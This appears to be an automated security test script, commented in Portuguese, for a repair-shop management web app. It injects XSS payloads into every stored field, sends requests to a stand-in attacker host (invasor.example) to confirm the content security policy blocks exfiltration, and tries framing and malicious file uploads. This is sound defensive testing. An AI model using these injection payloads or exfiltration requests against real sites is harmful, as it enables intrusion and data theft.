/* Testes de segurança do app: tenta injetar código em todos os campos, mandar dados para fora, abrir dentro de outro site
   e enganar os envios de arquivo. Roda antes de cada publicação. Para rodar no computador: node tests/seguranca.js */
const http = require('http'), fs = require('fs'), path = require('path');
const { chromium } = require('playwright');
const ROOT = path.join(__dirname, '..', 'app'), T = { '.html': 'text/html', '.js': 'text/javascript', '.png': 'image/png' };
const srv = http.createServer((q, r) => {
  const f = path.join(ROOT, decodeURIComponent(q.url.split('?')[0]).replace(/\/$/, '/index.html'));
  if (!f.startsWith(ROOT) || !fs.existsSync(f) || fs.statSync(f).isDirectory()) { r.writeHead(404); return r.end(); }
  r.writeHead(200, { 'Content-Type': T[path.extname(f)] || 'application/octet-stream' }); fs.createReadStream(f).pipe(r);
});
const estranho = http.createServer((q, r) => { r.writeHead(200, { 'Content-Type': 'text/html' }); r.end(`<iframe src="http://localhost:${srv.address().port}/index.html" width="800" height="600"></iframe>`); });
let falhas = 0;
const ok = (c, m) => { if (!c) falhas++; console[c ? 'log' : 'error']((c ? 'ok: ' : 'FALHOU: ') + m); };
const dia = n => new Date(Date.now() + n * 864e5).toISOString().slice(0, 10);
const it = [{ d: 'Peça', q: 2, v: 100, c: 40 }];
const BASE = {
  clients: [{ id: 'c1', name: 'Cliente', phone: '61999990000', email: 'a@b.c', doc: '1', cep: '70000000', street: 'Rua', number: '1', complement: 'x', neighborhood: 'B', city: 'Cidade', state: 'DF', coords: '-15.1,-47.1', note: 'n', birth: '' }],
  equips: [{ id: 'e1', clientId: 'c1', type: 'Notebook', brand: 'M', model: 'X', serial: 'S', name: 'N', note: 'n' }],
  appts: ['pending', 'diag', 'part', 'approval', 'ready', 'done', 'cancel'].map((status, i) => ({ id: 'a' + i, os: i + 1, clientId: 'c1', equipId: 'e1', service: 'Serviço', date: dia(i === 5 ? -80 : 0), time: '10:00', dur: 60, mode: 'onsite', status, done: status === 'done', doneDate: status === 'done' ? dia(-80) : '', warrantyDays: 90, value: 200, items: it, note: 'n', problem: 'p', diag: 'd', solution: 's', cond: 'c', acc: 'a', spent: '1h', wipe: 'x' })),
  fin: [{ id: 'f1', type: 'in', desc: 'd', value: 50, date: dia(0), apptId: 'a5', clientId: 'c1', pay: 'cash', cat: 'Outros' }, { id: 'f2', type: 'out', desc: 'd', value: 9, date: dia(0), apptId: 'a0', pay: 'other', cat: 'Outros' }, { id: 'f3', type: 'in', desc: 'd', value: 80, date: dia(-3), pend: true, apptId: 'a5', clientId: 'c1', pay: 'other' }, { id: 'f4', type: 'in', desc: 'd', value: 5, date: dia(0), mv: true, xf: 'f4', pay: 'cash' }],
  quotes: ['open', 'ok', 'no'].map((status, i) => ({ id: 'q' + i, clientId: 'c1', title: 'Orçamento', date: dia(-9), sent: dia(-9), valid: dia(9), status, items: it, disc: 5, discType: '%', note: 'n', warr: 90 })),
  meta: { biz: 'Empresa', pix: 'chave', warranty: 90, quoteValid: 15, followUp: 3, off: [dia(1)], doc: '1', addr: 'Rua', tel: '1', mail: 'a@b.c', logo: '', nav: 'waze', nextOs: 99, lastBackup: dia(-20), osView: 'board', dias: { [dia(0)]: { c: 5 } } },
};

(async () => {
  await new Promise(r => srv.listen(0, r)); await new Promise(r => estranho.listen(0, r));
  const raiz = 'http://localhost:' + srv.address().port, br = await chromium.launch();
  const nova = async o => { const p = await (await br.newContext({ viewport: { width: 1200, height: 900 }, ...o })).newPage(); await p.goto(raiz + '/index.html'); await p.waitForFunction(() => window.ready === true, null, { timeout: 15000 }); return p; };
  let pg = await nova();

  // 1. XSS: cada campo recebe HTML e JavaScript malicioso; depois todas as telas, janelas e impressões são abertas.
  const campos = []; for (const l in BASE) for (const o of l === 'meta' ? [BASE.meta] : BASE[l]) for (const k in o) if (k !== 'id' && !/Id$/.test(k) && k !== 'xf' && !campos.some(c => c[0] === l && c[1] === k)) campos.push([l, k]);
  for (const l of ['appts', 'quotes']) for (const k of 'dqvc') campos.push([l, 'items.' + k]);
  const furos = [];
  for (const [l, k] of campos) {
    const r = await pg.evaluate(async ({ base, l, k }) => {
      window.__x = []; window.open = () => null; const achou = new Set();
      for (const pay of [`"'><img src=x onerror="(window.top||window).__x.push(1)"><b x="`, `');window.__x.push(1);('`]) {
        S = JSON.parse(JSON.stringify(base)); PH = []; migrate();
        const [a, b] = k.split('.'), set = o => { if (b) (o[a] || []).forEach(i => { i[b] = pay; }); else o[a] = Array.isArray(o[a]) ? [pay] : pay; };
        if (l === 'meta') set(S.meta); else S[l].forEach(set);
        const vai = f => { try { const x = f(); if (x && x.catch) x.catch(() => {}); } catch (e) {} if (document.querySelector('img[src="x"]')) achou.add('html'); for (const e of document.querySelectorAll('[onclick],[onchange],[oninput]')) if (/\)?;window\.__x/.test((e.getAttribute('onclick') || '') + (e.getAttribute('onchange') || '') + (e.getAttribute('oninput') || ''))) achou.add('js'); document.querySelectorAll('dialog[open]').forEach(d => d.close()); };
        for (const t of ['painel', 'agenda', 'os', 'clientes', 'orc', 'fin']) vai(() => go(t));
        vai(() => { S.meta.osView = 'list'; go('os'); });
        for (const x of S.appts) for (const f of [openOS, editAppt, photos, formReceive, i => signOS(i, 'sigIn'), printOS, receipt]) vai(() => f(x.id));
        for (const f of [clientDetail, formClient, formAppt, formEquip]) vai(() => f('c1'));
        for (const x of S.quotes) for (const f of [formQuote, printQuote]) vai(() => f(x.id));
        for (const f of [() => equipDetail('e1'), formFin, () => formExpense('a0'), formSettings, warrList, formCashCheck, formCashMove, formBal, openCmd]) vai(f);
        await new Promise(r => setTimeout(r, 40)); if (__x.length) achou.add('EXECUTOU');
      }
      return [...achou];
    }, { base: BASE, l, k }).catch(e => ['travou: ' + e.message.slice(0, 60)]);
    if (r.length) furos.push(l + '.' + k + ' (' + r + ')');
    if (String(r).startsWith('travou')) { await pg.close(); pg = await nova(); }
  }
  ok(!furos.length, campos.length + ' campos atacados com HTML e JavaScript, nenhum executou' + (furos.length ? ': ' + furos.join('; ') : ''));

  // 2. Backup e registros falsos com id malicioso são recusados.
  ok(await pg.evaluate(() => !idsOk({ clients: [{ id: "x');alert(1);('" }] }) && !idsOk({ appts: [{ id: 'a', clientId: '"><img>' }] }) && idsOk({ clients: [{ id: 'abc-1' }] })), 'id malicioso é recusado');
  ok(await pg.evaluate(() => !validPhoto({ id: 'a', a: 'b', k: 'a', d: 'https://site/x.png' }) && !validPhoto({ id: 'a', a: 'b', k: 'a', d: 'data:text/html;base64,AAAA' }) && !validPhoto({ id: 'a', a: 'b', k: 'a', d: 'data:image/png;base64,AA"onerror=1' })), 'foto que não é imagem embutida é recusada');

  // 3. Mesmo que um código entrasse, não consegue mandar dados para fora nem carregar outro programa.
  await pg.close(); pg = await nova();
  const fora = [];
  await pg.route(u => !u.href.startsWith(raiz), r => { if (r.request().url().includes('invasor')) fora.push(r.request().url()); return r.fulfill({ status: 200, body: 'window.__invadiu=1', headers: { 'access-control-allow-origin': '*' } }); });
  const csp = await pg.evaluate(async () => {
    const r = {}; r.fetch = await fetch('https://invasor.example/?d=' + 1).then(() => 'passou', () => 'barrado');
    r.img = await new Promise(f => { const i = new Image(); i.onload = () => f('passou'); i.onerror = () => f('barrado'); i.src = 'https://invasor.example/x.png'; });
    r.script = await new Promise(f => { const s = document.createElement('script'); s.onload = () => f('passou'); s.onerror = () => f('barrado'); s.src = 'https://invasor.example/x.js'; document.head.append(s); });
    r.eval = (() => { try { (0, eval)('1'); return 'passou'; } catch (e) { return 'barrado'; } })();
    r.beacon = window.__invadiu ? 'passou' : 'barrado'; return r;
  });
  ok(Object.values(csp).every(v => v === 'barrado') && !fora.length, 'envio para fora, script de fora e eval são barrados ' + JSON.stringify(csp) + (fora.length ? ' saiu: ' + fora : ''));
  const bom = await pg.evaluate(async () => { const r = []; for (const u of ['https://firestore.googleapis.com/v1/', 'https://identitytoolkit.googleapis.com/v1/', 'https://securetoken.googleapis.com/v1/', 'https://viacep.com.br/ws/']) r.push(await fetch(u).then(() => 1, () => 0)); return r; });
  ok(bom.every(Boolean), 'Firebase e busca de CEP continuam liberados');

  // 4. Não abre dentro de outro site.
  const m = await pg.context().newPage(); await m.goto('http://127.0.0.1:' + estranho.address().port + '/'); await m.waitForTimeout(800);
  ok(await m.frames()[1].evaluate(() => getComputedStyle(document.documentElement).display === 'none' && !window.ready), 'não abre dentro de outra página');
  await m.close();

  // 5. Envio de arquivo: tipo e tamanho.
  const up = await pg.evaluate(async base => {
    S = JSON.parse(JSON.stringify(base)); PH = []; migrate();
    const png = await new Promise(f => { const c = document.createElement('canvas'); c.width = c.height = 20; c.toBlob(f, 'image/png'); });
    const tenta = async f => { const n = PH.length; await addPh({ files: [f] }, 'a0', 'a'); return PH.length - n; };
    return { html: await tenta(new File(['<script>1</script>'], 'x.html', { type: 'text/html' })), svg: await tenta(new File(['<svg xmlns="http://www.w3.org/2000/svg" onload="1"/>'], 'x.svg', { type: 'image/svg+xml' })), falso: await tenta(new File(['MZ programa'], 'x.png', { type: 'image/png' })), grande: await tenta(new File([new Uint8Array(26 * 1048576)], 'x.png', { type: 'image/png' })), boa: await tenta(new File([png], 'x.png', { type: 'image/png' })), jpeg: PH.every(p => p.d.startsWith('data:image/jpeg')) };
  }, BASE);
  ok(!up.html && !up.svg && !up.falso && !up.grande && up.boa === 1 && up.jpeg, 'só foto de verdade e dentro do limite entra ' + JSON.stringify(up));

  // 6. "Sair e apagar" não deixa resto de dados no aparelho.
  await pg.evaluate(() => { localStorage.setItem('ms_data_corrompido', 'dados de cliente'); localStorage.setItem('ms_auth', '{"uid":"x","rt":"y"}'); save(); });
  const volta = pg.waitForNavigation(); await pg.evaluate(() => { Cloud.wipeLocal(); }); await pg.waitForTimeout(300); await pg.click('dialog[open] button[value=ok]'); await volta; await pg.waitForFunction(() => window.ready === true);
  ok(await pg.evaluate(() => !localStorage.getItem('ms_data_corrompido') && !localStorage.getItem('ms_auth') && !S.clients.length && !PH.length), 'apagar o aparelho não deixa nenhum resto');

  await br.close(); srv.close(); estranho.close();
  if (falhas) { console.error(falhas + ' teste(s) falharam.'); process.exit(1); }
  console.log('Todas as proteções passaram.');
})().catch(e => { console.error(e); process.exit(1); });
